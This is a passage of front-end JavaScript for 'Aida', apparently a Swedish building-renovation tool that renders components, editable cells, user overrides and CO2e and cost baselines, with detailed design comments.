      html += '<div class="needs-meta-label">Antaganden Aida gjort</div>';
      html += '<ul class="needs-meta-list needs-meta-assumptions">';
      assumptions.forEach(a => { html += '<li>' + esc(a) + '</li>'; });
      html += '</ul>';
    }
    html += '</div><div>';
    if (clarify.length) {
      html += '<div class="needs-meta-label">Aida hade g\u00e4rna vetat</div>';
      html += '<ul class="needs-meta-list needs-meta-clarify">';
      clarify.forEach(q => { html += '<li>' + esc(q) + '</li>'; });
      html += '</ul>';
    }
    html += '</div></div>';
  }

  html += '</div></div>';
  return html;
}

function _populateNeedsTextarea() {
  // Populate the textarea via .value (not innerHTML) so the raw inferred
  // text \u2014 including quotes and ampersands \u2014 is preserved verbatim.
  const ta = document.getElementById('naInferredEdit');
  if (!ta) return;
  const na = state.project && state.project.needs_analysis;
  ta.value = (na && na.inferred) || '';
}

function toggleNeedsEdit() {
  const ta = document.getElementById('naInferredEdit');
  const block = document.getElementById('aidaVoiceBlock');
  if (!ta || !block) return;
  _naEditSnapshot = ta.value;  // remember pre-edit value
  block.classList.add('is-editing');
  ta.focus();
}

function cancelNeedsEdit() {
  const ta = document.getElementById('naInferredEdit');
  const block = document.getElementById('aidaVoiceBlock');
  if (!ta || !block) return;
  // Restore from the pre-edit snapshot \u2014 not from state.project, which may
  // have been mutated by a concurrent chat-agent update during the edit.
  ta.value = _naEditSnapshot != null ? _naEditSnapshot : ta.value;
  _naEditSnapshot = null;
  block.classList.remove('is-editing');
}

function saveNeedsEdit() {
  const ta = document.getElementById('naInferredEdit');
  if (!ta) return;
  const newVal = ta.value.trim();
  if (!state.project.needs_analysis) state.project.needs_analysis = {from_user:'',inferred:'',assumptions:[],would_clarify:[]};
  state.project.needs_analysis.inferred = newVal;
  _naEditSnapshot = null;
  if (typeof scheduleAutoSave === 'function') scheduleAutoSave();
  renderProjektContent();
}

// Section renderers, split in two (orchestration-redesign §12.2, step 1).
//
// <name>Html(st) is pure: state in, HTML string out, no DOM. render<Name>Content()
// keeps the old name and every call site, writes into the tab and binds events.
// The split is what lets the same section render into a tab (Stegvis) or into
// the sheet (Chatt) without a second copy of the markup. Nothing about the
// output changes here; scripts/test_render_parity.js holds that to the letter.
//
// The pure half takes state as an argument rather than reading the global, so a
// caller can render a snapshot. Event handlers stay in the DOM half and keep
// reading the global `state`, because they fire later, when it has moved on.
// `cfg` arrives in step 2, when there is something for it to vary.
// cfg.hideTitle: the sheet prints the section name in its own header, so the
// renderer must not print it a second time. Absent cfg means the tab view, which
// is what every existing caller wants and what the parity test pins.
// An editable cell carries the two things the commit needs, and nothing else:
// which component, which field. The old value rides along so a blur that changed
// nothing can return without a round trip.
function cellInput(cid, field, value, label, type) {
  const v = value == null ? '' : String(value);
  return '<input class="cell-input" data-cid="' + esc(cid) + '" data-field="' + field + '"' +
         ' data-was="' + esc(v) + '" value="' + esc(v) + '" aria-label="' + esc(label) + '"' +
         (type === 'number' ? ' type="number" min="0" step="any"' : ' type="text"') + '>';
}

// Unit is a closed set: add_component rejects anything outside m2/st/lm/kg, so
// a free-text cell could only produce a rejection the user has to guess their
// way out of. An unrecognised stored unit is kept as an option so an older
// analysis does not silently have its unit rewritten by the act of opening it.
const CELL_UNITS = ['m2', 'st', 'lm', 'kg'];
function cellUnit(cid, unit) {
  const cur = unit == null ? '' : String(unit);
  const opts = CELL_UNITS.concat(CELL_UNITS.indexOf(cur) === -1 && cur ? [cur] : []);
  return '<select class="cell-input" data-cid="' + esc(cid) + '" data-field="unit"' +
         ' data-was="' + esc(cur) + '" aria-label="Enhet">' +
         opts.map(u => '<option value="' + esc(u) + '"' + (u === cur ? ' selected' : '') + '>' + esc(u) + '</option>').join('') +
         '</select>';
}

function projektHtml(st, cfg) {
  const d = st.project;
  let html = (cfg && cfg.hideTitle) ? '' : '<div class="section-title">Projektinformation</div>';
  html += renderNeedsAnalysis(d.needs_analysis);
  html += '<div class="comp-card"><div class="comp-card-header"><h3>' + esc(d.building_type) + ', ' + esc(d.area_bta) + ' m\u00b2 BTA' + (d.name ? ' (' + esc(d.name) + ')' : '') + '</h3>'
    // The building year, or that none was given. Sara's "bygg\u00e5r 1974." read as
    // unknown in October 2026, and an absent line could not show it either way.
    + '<div class="alt-qty-line" id="projectYear">Bygg\u00e5r: ' + (d.construction_year ? esc(d.construction_year) : 'inte angivet') + '</div></div>';
  const edit = !!(cfg && cfg.editable);
  html += '<table class="comp-table"><thead><tr><th>Komponent</th><th>Antal</th><th>Enhet</th><th>Kategori</th><th>K\u00e4lla</th>' + (edit ? '<th></th>' : '') + '</tr></thead><tbody>';
  d.components.forEach(c => {
    const usage = c.usage_context ? '<div class="usage-context"><span class="usage-context-label">Anv\u00e4ndning</span>' + esc(c.usage_context) + '</div>' : '';
    if (edit) {
      html += '<tr>' +
        '<td>' + cellInput(c.id, 'name', c.name, 'Namn') + usage + '</td>' +
        '<td class="cell-num">' + cellInput(c.id, 'quantity', c.quantity, 'Antal', 'number') + '</td>' +
        '<td>' + cellUnit(c.id, c.unit) + '</td>' +
        '<td>' + cellInput(c.id, 'category', c.category, 'Kategori') + '</td>' +
        '<td>' + quantitySourceBadge(c.quantity_source) + '</td>' +
        '<td><button class="cell-remove" data-remove="' + esc(c.id) + '" title="Ta bort ' + esc(c.name) + '" aria-label="Ta bort ' + esc(c.name) + '">&#xD7;</button></td>' +
        '</tr>';
    } else {
      html += '<tr>' +
        '<td>' + '<div style="font-weight:500">' + esc(c.name) + '</div>' + usage + '</td>' +
        '<td>' + esc(c.quantity) + '</td>' +
        '<td>' + esc(c.unit) + '</td>' +
        '<td>' + esc(c.category || '\u2013') + '</td>' +
        '<td>' + quantitySourceBadge(c.quantity_source) + '</td>' +
        '</tr>';
    }
  });
  html += '</tbody></table>';
  if (edit) {
    html += '<div class="cell-add"><button id="addCompBtn" type="button">L\u00e4gg till komponent</button></div>';
  }
  html += '</div>';
  html += riktlinjerCardHtml(d.riktlinjer);
  if (d.description) {
    html += '<div class="comp-card" style="margin-top:12px"><div class="comp-card-header"><h3>Beskrivning</h3></div><div style="padding:12px 16px;font-size:14px;color:var(--kk-gray-500);line-height:1.5">' + esc(d.description) + '</div></div>';
  }
  return html;
}

function renderProjektContent() {
  // Henric, 2026-09-08: Stegvis gets editable cells too, gates and all. The two
  // views differ in how much the tool steers, not in what you are allowed to fix.
  document.getElementById('resultContent').innerHTML = projektHtml(state, {editable: true});
  _populateNeedsTextarea();
  bindCells();
}

// === Editable cells (orchestration-redesign §12.4) ===
//
// Rule 1: a cell and the chat are two doors onto the same mutation. The cell does
// not edit state; it posts to /api/mutate, which runs the same function the chat
// agent's tool calls, and the answer comes back through applyAgentStateUpdates
// exactly like a chat turn. So a cell cannot invent its own idea of what goes
// stale, and the scoped reruns happen either way.
//
// Rule 3: a cell is locked while anything is running. Without it an edit made
// during a rerun is overwritten by that rerun's answer, silently.
let _mutationInFlight = false;

function cellsLocked() { return _mutationInFlight || _runInFlight; }

function setCellsDisabled(on) {
  // "Ångra val" and the choice controls too: a chat reply in flight carries
  // the selections as they were sent, and would put back an undone choice or
  // take away a new one when it lands.
  document.querySelectorAll('.cell-input, .cell-remove, #addCompBtn, .undo-choice, '
    + '.alt-row input[type=radio], .pick-toggle input, input.pick-qty').forEach(el => { el.disabled = on; });
}

function bindCells() {
  document.querySelectorAll('.cell-input').forEach(el => {
    // 'change', not 'input': commit on blur or Enter, not on every keystroke.
    el.onchange = () => commitCell(el);
    el.onkeydown = e => {
      if (e.key === 'Enter') { e.preventDefault(); el.blur(); }
      // Escape puts the cell back the way it was without a round trip.
      else if (e.key === 'Escape') { el.value = el.dataset.was; el.blur(); }
    };
  });
  document.querySelectorAll('.cell-remove').forEach(el => {
    el.onclick = () => removeComponentCell(el.dataset.remove);
  });
  const add = document.getElementById('addCompBtn');
  if (add) add.onclick = () => addComponentCell();
  if (cellsLocked()) setCellsDisabled(true);
}

// An as-built cell is the same kind of cell with a different destination: it
// describes what was installed, not what is planned, so it must not land in
// update_component and quietly rewrite the plan. Same lock, same escape key,
// same round trip; one attribute decides which tool it reaches.
function asBuiltInput(cid, field, value, label, type) {
  const v = value == null ? '' : String(value);
  return '<input class="cell-input" data-ab="1" data-cid="' + esc(cid) + '" data-field="' + field + '"' +
         ' data-was="' + esc(v) + '" value="' + esc(v) + '" aria-label="' + esc(label) + '"' +
         (type === 'number' ? ' type="number" min="0" step="any"' : ' type="text"') + '>';
}

const AS_BUILT_NUMERIC = ['quantity', 'actual_cost', 'transport_km'];

function commitAsBuiltCell(el) {
  const raw = el.value.trim();
  if (raw === (el.dataset.was || '')) return;
  const field = el.dataset.field;
  const input = {component_id: el.dataset.cid};
  if (AS_BUILT_NUMERIC.indexOf(field) !== -1) {
    // Empty clears the field rather than writing a zero. Zero kronor is a
    // statement (donated, already owned); blank is the absence of one, and the
    // outcome table renders the two differently on purpose.
    if (raw === '') { input[field] = null; }
    else {
      const n = Number(raw);
      if (!(n >= 0)) {
        addMsg('Värdet måste vara ett tal, noll eller större.', 'system');
        el.value = el.dataset.was;
        return;
      }
      input[field] = n;
    }
  } else {
    input[field] = raw;
  }
  el.classList.add('saving');
  return sendMutation('set_as_built', input);
}

function commitCell(el) {
  if (el.dataset.ab) return commitAsBuiltCell(el);
  const value = el.value.trim();
  if (value === (el.dataset.was || '')) return;   // blur without an edit
  const field = el.dataset.field;
  if (field === 'name' && !value) {
    addMsg('En komponent måste ha ett namn. Ta bort raden i stället om den inte ska vara med.', 'system');
    el.value = el.dataset.was;
    return;
  }
  const input = {component_id: el.dataset.cid};
  if (field === 'quantity') {
    const n = Number(value);
    if (!(n > 0)) {
      addMsg('Mängden måste vara ett tal större än noll.', 'system');
      el.value = el.dataset.was;
      return;
    }
    input.quantity = n;
  } else {
    input[field] = value;
  }
  el.classList.add('saving');
  return sendMutation('update_component', input);
}

function removeComponentCell(cid) {
  const comp = (state.project && state.project.components || []).find(c => c.id === cid);
  if (!comp) return;
  if (!confirm('Ta bort ' + comp.name + '? Baslinje, alternativ och val för just den komponenten försvinner. Övriga rörs inte.')) return;
  return sendMutation('remove_component', {component_id: cid});
}

function addComponentCell() {
  const name = (prompt('Vad ska läggas till?') || '').trim();
  if (!name) return;
  const qty = Number((prompt('Hur många eller hur mycket? (bara siffran)') || '').trim());
  if (!(qty > 0)) { addMsg('Ingen komponent tillagd: mängden måste vara ett tal större än noll.', 'system'); return; }
  const unit = (prompt('Enhet: m2, st, lm eller kg') || '').trim();
  if (CELL_UNITS.indexOf(unit) === -1) { addMsg('Ingen komponent tillagd: enheten måste vara m2, st, lm eller kg.', 'system'); return; }
  return sendMutation('add_component', {name, quantity: qty, unit, quantity_source: 'user_specified'});
}

async function sendMutation(tool, input) {
  if (cellsLocked()) return;
  _mutationInFlight = true;
  setCellsDisabled(true);
  const epoch = analysisEpoch;
  try {
    const r = await authFetch('/api/mutate', {
      method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({tool, input, project: state.project, baseline: state.baseline,
                            alternatives: state.alternatives, selections: state.selections,
                            overrides: state.overrides, as_built: state.as_built}),
    });
    const d = await r.json();
    if (lateReply(epoch)) return;
    if (d.error) { addMsg('Fel: ' + d.error, 'system'); refreshResults(); return; }
    // A refused edit is not a failure to report as one: the handler explains why
    // ("det finns redan en komponent som heter..."), and the view goes back to
    // what is actually stored so the cell never shows a value the state lacks.
    if (!d.ok) { addMsg(d.message, 'system'); refreshResults(); return; }
    addMsg(d.message, 'system');
    applyAgentStateUpdates(d.state_updates);
    refreshResults();
    const pending = d.state_updates && d.state_updates.pending_actions;
    if (pending && pending.length) {
      // Hand the lock over, do not drop it. These reruns are dispatched with
      // orchestrated=true, and that flag is exactly what stops them calling
      // setLoading, because it was written for runChat which already holds the
      // lock around the whole sequence. So nobody holds it here unless we do,
      // and an unlocked rerun is the worst window there is: applyAgentStateUpdates
      // replaces baseline, alternatives and selections wholesale, so a second
      // edit sent meanwhile answers from the pre-rerun snapshot and its reply
      // overwrites everything the rerun had merged in. setLoading also greys the
      // chat input and shows the working indicator, which is what should be on
      // screen while a run the user's own edit started is still going.
      setLoading(true);
      _mutationInFlight = false;
      try {
        await processPendingActions(pending);
      } finally {
        // After a switch the indicator belongs to the analysis on screen.
        if (epoch === analysisEpoch) setLoading(false);
      }
    }
  } catch (e) {
    if (lateReply(epoch)) return;
    addMsg('Ändringen gick inte igenom: ' + e.message, 'system');
    refreshResults();
  } finally {
    _mutationInFlight = false;
    setCellsDisabled(cellsLocked());
  }
}

// === Overrides (orchestration-redesign §12.5) ===
//
// Twin of `apply` in src/aida/overrides.py. It exists because the view renders
// without asking the server, and the report is written without asking the
// browser; there is no single runtime both read from. The twin is allowed,
// drifting is not: scripts/test_overrides_agree.js runs the same fixtures
// through both and requires identical output.
//
// The same baseline figure lives in four places at once - the baseline bag, the
// alternatives bag's baseline row, the selection's baseline field, and the
// selected alternative itself when the user chose "Baslinje". One override has
// to reach all four, or the sheet contradicts itself half a screen apart.
const OVERRIDE_FIELDS = ['baseline_co2e', 'baseline_cost'];
const OVERRIDE_NOTE_MAX = 120;
const OVERRIDE_LABELS = {baseline_co2e: 'Baslinje CO₂e', baseline_cost: 'Baslinje kostnad'};

function overrideOf(cid, field) {
  const entry = state.overrides && state.overrides[cid];
  const one = entry && entry[field];
  return (one && one.value !== undefined && one.value !== null) ? one : null;
}

function hasOverrides(ov) {
  if (!ov) return false;
  return Object.keys(ov).some(cid => OVERRIDE_FIELDS.some(f => {
    const one = ov[cid] && ov[cid][f];
    return one && one.value !== undefined && one.value !== null;
  }));
}

// Returns a state-shaped object with the overrides laid on. Never mutates the
// argument: the stored bags stay exactly what the pipeline produced, which is
// what makes "what would Aida have said?" answerable at any point.
function effectiveState(st) {
  const ov = st.overrides;
  if (!hasOverrides(ov)) return st;
  const out = Object.assign({}, st);
  out.baseline = st.baseline ? JSON.parse(JSON.stringify(st.baseline)) : st.baseline;
  out.alternatives = st.alternatives ? JSON.parse(JSON.stringify(st.alternatives)) : st.alternatives;
  out.selections = st.selections ? JSON.parse(JSON.stringify(st.selections)) : st.selections;

  Object.keys(ov).forEach(cid => {
    const co2e = (ov[cid] && ov[cid].baseline_co2e) || null;
    const cost = (ov[cid] && ov[cid].baseline_cost) || null;
    if (!co2e && !cost) return;

    if (out.baseline && out.baseline.components) {
      out.baseline.components.forEach(c => {
        if (c.component_id !== cid) return;
        if (co2e) { c.co2e_kg = co2e.value; c.co2e_override = co2e.note; }
        if (cost) { c.cost_sek = cost.value; c.cost_override = cost.note; }
      });
    }
    if (out.alternatives && out.alternatives.components) {
      out.alternatives.components.forEach(c => {
        if (c.component_id !== cid) return;
        if (co2e) { c.baseline_co2e_kg = co2e.value; c.baseline_co2e_override = co2e.note; }
        if (cost) { c.baseline_cost_sek = cost.value; c.baseline_cost_override = cost.note; }
      });
    }
    // hasOwnProperty, not out.selections[cid]. A key named "__proto__" survives
    // JSON.parse as a real own key, and indexing a plain object with it hands
    // out Object.prototype to write on - so one such key in a saved analysis
    // would corrupt every object in the tab on load. It cannot come through the
    // handlers, which check the id against the project, but it can come through
    // a hand-edited analysis, and then it is re-applied on every load. Python's
    // dict.get is inert here, which is exactly why the JS side has to say so.
    const sel = (out.selections && Object.prototype.hasOwnProperty.call(out.selections, cid))
      ? out.selections[cid] : null;
    if (sel) {
      const chosen = sel.selected_alternative;
      // "Baslinje" as a choice means the selected figure IS the baseline figure.
      // Overriding one and not the other would put two different numbers for the
      // same decision in the same report.
      const pickedBaseline = chosen && chosen.name === 'Baslinje';
      if (co2e) {
        sel.baseline_co2e_kg = co2e.value;
        sel.baseline_co2e_override = co2e.note;
        if (pickedBaseline) { chosen.co2e_kg = co2e.value; chosen.co2e_override = co2e.note; }
      }
      if (cost) {
        sel.baseline_cost_sek = cost.value;
        sel.baseline_cost_override = cost.note;
        if (pickedBaseline) { chosen.cost_sek = cost.value; chosen.cost_override = cost.note; }
      }
    }
  });
  return out;
}

// The line the chat writes when a baseline is done, and the one restoreUI
// reconstructs when an analysis is reopened without its chat log. One function
// because it is one sentence: two copies drifted apart is how the same screen
// ended up able to show two different totals. It sums the effective state for
// the same reason the tab beside it renders the effective state - a manually set
// figure survives a rerun, so the raw response is no longer what anyone sees.
function baselineDoneMsg() {
  const shown = effectiveState(state).baseline.components;
  const co2 = co2Rollup(shown);
  if (co2.missing.length) {
    return 'Baslinje klar: **' + Math.round(co2.total).toLocaleString('sv') + ' kg CO₂e** för '
      + (shown.length - co2.missing.length) + ' av ' + shown.length + ' komponenter. Saknar klimatvärde: '
      + co2.missing.join(', ') + '.';
  }
  return 'Baslinje klar: **' + Math.round(co2.total).toLocaleString('sv')
    + ' kg CO₂e** totalt för ' + shown.length + ' komponenter.';
}

// Same shape as gwpBasisBadge (#550): a number with a different origin than the
// rest must never look like the rest. The note is the whole point, so it is in
// the title where a hover reaches it and in the report where a reader does.
// "Manuellt" is the same word the report's appendix uses, deliberately: one name
// for one thing across the sheet, the document and the chat.
function overrideBadge(note) {
  if (!note) return '';
  return ' <span class="source-badge source-manual" title="' + esc(note) + '">Manuellt</span>';
}

// Which cell has its editor open. One at a time: two open forms in one table
// would let someone start a figure in one and save it from the other.
let _overrideOpen = null;

function openOverride(cid, field) {
  if (cellsLocked()) return;
  _overrideOpen = {cid: cid, field: field};
  refreshResults();
  const el = document.getElementById('ovValue');
  if (el) { el.focus(); el.select(); }
}

function closeOverride() {
  _overrideOpen = null;
  refreshResults();
}

// The number itself is the affordance, so a dense numeric column gains no icon
// per row. It wraps rather than appends: an empty span next to the figure is a
// zero-width target, which is the same as no target at all. Outside an editable
// configuration it returns the html untouched, so the pinned renderer output
// stays byte-identical.
function overrideEdit(html, cid, field, note, cfg) {
  if (!(cfg && cfg.editable) || !cid) return html;
  return '<span class="override-open" onclick="openOverride(\'' + esc(cid) + '\',\'' + field
    + '\')" title="' + (note ? 'Ändra det manuella värdet' : 'Ange ett eget värde')
    + '">' + html + '</span>';
}

// Aida's own figure, read from the stored bag rather than from the row we were
// handed. The row comes from effectiveState, so on an overridden cell it already
// carries the user's number - and the form was promising to restore "Aidas
// beräknade värde (213)" when 213 was the very number they had typed.
function computedOf(cid, field) {
  const src = ((state.baseline || {}).components || []).filter(c => c.component_id === cid)[0];
  if (!src) return 0;
  return (field === 'baseline_co2e' ? src.co2e_kg : src.cost_sek) || 0;
}

// A full-width row under the component's own, because a note field cannot live
// in a right-aligned numeric cell and shrinking it to fit would say the note is
// an afterthought. It is the part that makes the number legitimate.
function overrideFormRow(c, cfg) {
  if (!(cfg && cfg.editable) || !_overrideOpen || _overrideOpen.cid !== c.component_id) return '';
  const field = _overrideOpen.field;
  const current = overrideOf(c.component_id, field);
  const computed = computedOf(c.component_id, field);
  const unit = field === 'baseline_co2e' ? 'kg CO₂e' : 'SEK';
  const value = current ? current.value : (computed > 0 ? Math.round(computed) : '');
  return '<tr class="override-row"><td colspan="5">'
    + '<div class="override-form">'
    + '<div><label for="ovValue">' + OVERRIDE_LABELS[field] + ' (' + unit + ')</label>'
    + '<input class="ov-value" id="ovValue" type="number" min="0" step="any" value="' + esc(String(value)) + '"></div>'
    + '<div class="ov-note"><label for="ovNote">Var kommer siffran ifrån?</label>'
    + '<input id="ovNote" type="text" maxlength="' + OVERRIDE_NOTE_MAX + '" value="'
    + esc(current ? current.note : '') + '" placeholder="Till exempel EPD S-P-01234 eller ramavtal 2025-114"></div>'
    // The buttons live in their own box so a narrow results panel wraps them as
    // a group. Loose in the flex row, Avbryt kept the line and Spara dropped
    // below it, which puts the primary action where nothing else is.
    + '<div class="ov-actions">'
    + '<button type="button" class="btn-na-cancel" onclick="closeOverride()">Avbryt</button>'
    + '<button type="button" class="btn-na-save" onclick="saveOverride()">Spara värdet</button>'
    + (current ? '<button type="button" class="btn-na-cancel ov-clear" onclick="clearOverride()">Använd Aidas värde igen</button>' : '')
    + '</div>'
    + '<div class="override-hint" id="ovHint">Aidas beräknade värde ('
    + (computed > 0 ? fmtNum(computed) + ' ' + unit : 'saknas') + ') sparas kvar och visas igen om du tar bort ditt.</div>'
    + '</div></td></tr>';
}

function saveOverride() {
  if (!_overrideOpen) return;
  const value = (document.getElementById('ovValue') || {}).value;
  const note = ((document.getElementById('ovNote') || {}).value || '').trim();
  const hint = document.getElementById('ovHint');
  // Said as direction, not as a complaint: the note is what lets a reader of the
  // report judge the number, so the form explains what to write rather than
  // reporting that a field is empty.
  if (!note) {
    if (hint) { hint.className = 'override-hint bad'; hint.textContent = 'Skriv var siffran kommer ifrån, till exempel ett EPD-nummer eller ett ramavtal. Det följer med till rapporten.'; }
    const el = document.getElementById('ovNote'); if (el) el.focus();
    return;
  }
  if (!(Number(value) >= 0) || value === '') {
    if (hint) { hint.className = 'override-hint bad'; hint.textContent = 'Värdet måste vara ett tal, noll eller större.'; }
    const el = document.getElementById('ovValue'); if (el) el.focus();
    return;
  }
  const target = _overrideOpen;
  _overrideOpen = null;
  return sendMutation('set_override', {component_id: target.cid, field: target.field,
                                       value: Number(value), note: note});
}

function clearOverride() {
  if (!_overrideOpen) return;
  const target = _overrideOpen;
  _overrideOpen = null;
  return sendMutation('clear_override', {component_id: target.cid, field: target.field});
}

// Baseline costs come from the LLM and can be absent. Same rule as everywhere
// else: an absent price is not zero kronor.
// The CO2e side of the same rule: a row without a figure is left out of the
// total and named, never summed as 0 (as in summaryTotals and compute_aggregate).
function co2Rollup(rows) {
  const isFig = v => typeof v === 'number' && Number.isFinite(v);
  const known = rows.filter(c => isFig(c.co2e_kg));
  return {
    total: known.reduce((s, c) => s + c.co2e_kg, 0),
    missing: rows.filter(c => !isFig(c.co2e_kg)).map(c => c.component_name || c.name || ''),
  };
}

function knownCostRollup(rows) {
  const priced = rows.filter(c => c.cost_sek > 0 || costInPart(c.component_id));
  return {
    known: priced.reduce((s,c) => s + c.cost_sek, 0),
    unpriced: rows.filter(c => !(c.cost_sek > 0) && !costInPart(c.component_id)).map(c => c.component_name || c.name || ''),
    pricedCount: priced.length,
    total: rows.length,
  };
}

// Small-caps label above a value, the idiom the Boverket-produkt line already
// used. Factored out so the three transparency lines cannot drift apart.
function subLine(label, valueHtml) {
  return '<div style="font-size:12px;color:var(--kk-gray-500);margin-top:3px;font-style:italic">'
    + '<span style="font-style:normal;font-weight:500;color:var(--kk-gray-500);font-size:12px;letter-spacing:0.8px;text-transform:uppercase;display:block;margin-bottom:1px">'
    + label + '</span>' + valueHtml + '</div>';
}

function fmtNum(n) {
  if (n === null || n === undefined || isNaN(n)) return '';
  // Two decimals matter at the low end: paint is 0.55 kg/m², and rounding that
  // to "1" would make the most-questioned number on the page look invented.
  const dec = Math.abs(n) < 10 ? 2 : (Math.abs(n) < 100 ? 1 : 0);
  return Number(n).toLocaleString('sv', { maximumFractionDigits: dec });
}

// What the number rests on, in the user's terms. The spread is the honest part:
// a typvärde is one point in a distribution, and showing the range is what lets
// someone judge whether it is a tight estimate or a wide guess.
function basisLine(c) {
  const b = c.basis;
  // A split subtype (ventilation/aggregat) with too few EPDs: the category
  // does have a typvärde, but for other products, and the row must say it was
  // not used rather than leave the reader to assume it was.
  if (b && b.kind === 'saknar_typvärde') {
    return subLine(esc(b.label || 'Inget EPD-typvärde'), esc(b.reason || ''));
  }
  if (!b || b.kind !== 'epd_typvärde') return '';
  const n = b.sample_size;
  // How many makers the mean is over (one vote each), when the analysis was
  // computed after 2026-12-01; older ones carry no such count.
  let txt = n + ' EPD:er' + (b.groups ? ' från ' + b.groups + ' tillverkare' : '');
  if (b.min !== null && b.min !== undefined && b.max !== null && b.max !== undefined) {
    txt += ', spann ' + fmtNum(b.min) + ' till ' + fmtNum(b.max);
  }
  if (b.full_median !== null && b.full_median !== undefined) {
    txt += ', median ' + fmtNum(b.full_median);
  }
  // A subtype request that fell back to the category is the case worth calling
  // out: the user asked about vinyl and got all floors. Saying so is the whole
  // point of carrying `level` through instead of inferring it.
  let scope = '';
  if (b.level === 'category' && b.requested_subtype) {
    scope = '<div style="color:var(--kk-dark-red);margin-top:1px">För få EPD:er för '
      + esc(b.requested_subtype) + ', visar hela kategorin (flera materialtyper)</div>';
  }
  return subLine(esc(b.label || 'EPD-typvärde'), txt + scope);
}

function baslinjeHtml(st, cfg) {
  const d = st.baseline;
  const co2 = co2Rollup(d.components);
  const total = co2.total;
  const cost = knownCostRollup(d.components);
  let html = (cfg && cfg.hideTitle) ? '' : '<div class="section-title">Baslinje (NollCO2-metoden)</div>';
  html += '<div class="method-label">Klimatmått: livscykelskedena A1-A3. Baslinjen är GWP-GHG, som Boverkets klimatdatabas, där källan anger det.</div>';
  html += '<div class="source-legend"><span><span class="source-badge source-verified">EPD</span> Verifierad k\u00e4lla</span><span><span class="source-badge source-aggregate">EPD-typvärde</span> Kategori-typvärde (medel per tillverkare)</span><span><span class="source-badge source-estimate">Est.</span> Uppskattning</span></div>';
  html += '<div class="summary">';
  html += '<div class="card"><div class="card-title">Total CO\u2082e</div><div class="value">' + Math.round(total).toLocaleString('sv') + '</div><div class="sublabel">kg CO\u2082e' + (co2.missing.length ? ' för ' + (d.components.length - co2.missing.length) + ' av ' + d.components.length + ' komponenter' : '') + '</div></div>';
  html += '<div class="card"><div class="card-title">' + (cost.unpriced.length ? 'Kostnad (delsumma)' : 'Total kostnad') + '</div><div class="value">' + Math.round(cost.known).toLocaleString('sv') + '</div><div class="sublabel">' + (cost.unpriced.length ? 'SEK för ' + cost.pricedCount + ' av ' + cost.total + ' komponenter' : 'SEK') + '</div></div>';
  html += '<div class="card"><div class="card-title">Komponenter</div><div class="value">' + d.components.length + '</div><div class="sublabel">st</div></div>';
  if (cost.unpriced.length) {
    html += '<div style="grid-column:1/-1;font-size:12px;color:var(--kk-dark-red);margin-top:-4px">Saknar pris: ' + esc(cost.unpriced.join(', ')) + '. Ingen prisuppgift hittades, posten är alltså inte gratis.</div>';
  }
  if (co2.missing.length) {
    html += '<div style="grid-column:1/-1;font-size:12px;color:var(--kk-dark-red);margin-top:-4px">Saknar klimatvärde: ' + esc(co2.missing.join(', ')) + '. Komponenten räknas inte med i summan.</div>';
  }
  html += '</div>';
  html += '<div class="comp-card"><div class="comp-card-header"><h3>Per komponent</h3></div>';
  html += '<table class="comp-table"><thead><tr><th>Komponent</th><th style="text-align:right">CO\u2082e (kg)</th><th>Klimatk\u00e4lla</th><th style="text-align:right">Kostnad (SEK)</th><th>Prisk\u00e4lla</th></tr></thead><tbody>';
  d.components.forEach(c => {
    // boverket_product is set only when the component's standard material is
    // genuinely in Boverket (same material, e.g. gips→gips). Cross-material
    // proxies are no longer used — components Boverket lacks get an EPD-typvärde
    // instead, with boverket_product empty.
    const productLine = c.boverket_product ? subLine('Boverket-produkt', esc(c.boverket_product)) : '';
    // "Vilket golv har den räknat på?" A golv category aggregate spans a factor
    // of three, so the total alone does not identify a material. This is the
    // standard material the baseline agent named from building type and the
    // component's function — the assumption the whole number rests on, and the
    // one a förvaltare is most likely to disagree with.
    const materialLine = c.assumed_material ? subLine('Antaget standardmaterial', esc(c.assumed_material)) : '';
    // Per-unit figure with the multiplication spelled out, so the total is
    // checkable by hand rather than something to take on faith. Suppressed when
    // the total is overridden: the stored per-unit figure is Aida's and no
    // longer multiplies out to what the column shows, and a multiplication that
    // does not add up is worse than none.
    const perUnit = (c.co2e_per_unit > 0 && c.unit && !c.co2e_override)
      ? '<div style="font-size:12px;color:var(--kk-gray-500);margin-top:2px">' + fmtNum(c.co2e_per_unit) + ' kg CO₂e/' + esc(c.unit) + ' × ' + fmtNum(c.quantity) + ' ' + esc(c.unit) + '</div>'
      : '';
    // An overridden figure is marked in the cell it replaced, not only in the
    // report. Someone reading the sheet has to be able to see which numbers are
    // theirs without opening the document.
    const co2eCell = overrideEdit((typeof c.co2e_kg === 'number' && Number.isFinite(c.co2e_kg))
                                    ? Math.round(c.co2e_kg).toLocaleString('sv') : '—',
                                  c.component_id, 'baseline_co2e', c.co2e_override, cfg)
      + overrideBadge(c.co2e_override) + perUnit;
    const costCell = overrideEdit(
        (c.cost_sek > 0
          ? Math.round(c.cost_sek).toLocaleString('sv')
          : (costInPart(c.component_id) ? inPartCell()
            : '<span style="color:var(--kk-gray-500)">Pris saknas</span>')),
        c.component_id, 'baseline_cost', c.cost_override, cfg)
      + overrideBadge(c.cost_override);
    html += '<tr><td style="font-weight:500">' + esc(c.component_name) + materialLine + '</td><td style="text-align:right">' + co2eCell + '</td><td style="font-size:12px">' + formatSource(c.source) + productLine + basisLine(c) + '</td><td style="text-align:right">' + costCell + '</td><td style="font-size:12px">' + esc(c.cost_source || '') + '</td></tr>';
    html += overrideFormRow(c, cfg);
  });
  html += '</tbody></table></div>';
  return html;
}

function renderBaslinjeContent() {
  document.getElementById('resultContent').innerHTML = baslinjeHtml(effectiveState(state), {editable: true});
}

// The asking price of one listed article, for a Palats row whose component is
// counted in m2, lm or kg ("725 kr/st *"), or 0 for every other row. How much of
// the need an article covers is unknown, so it is not the component's cost and
// must never be summed or ranked as one. Rows built since 2026-09-30 carry it in
// article_price_sek with cost_sek 0. Analyses saved before that hold it in
// cost_sek, recognisable only by the trailing " *" on a Palats row. Twin of
// aggregate.article_price in Python.
function articlePrice(alt) {
  if (!alt) return 0;
  if (alt.article_price_sek > 0) return alt.article_price_sek;
  const legacy = alt.article_price_sek === undefined
    && String(alt.name || '').trim().endsWith('*')
    && String(alt.source || '').indexOf('[Palats]') === 0;
  return (legacy && alt.cost_sek > 0) ? alt.cost_sek : 0;
}

// Climate benefit per krona. Johanna, juni 2026: "Alternativen ska visas med
// bäst klimatnytta per krona, oavsett återbruk eller nyproducerade alternativ."
// Henric confirmed the sort key on 2026-06-10: kr per saved kg CO2e, lowest
// first. Until now the table simply showed whatever order the agent produced.
function altValue(comp, alt) {
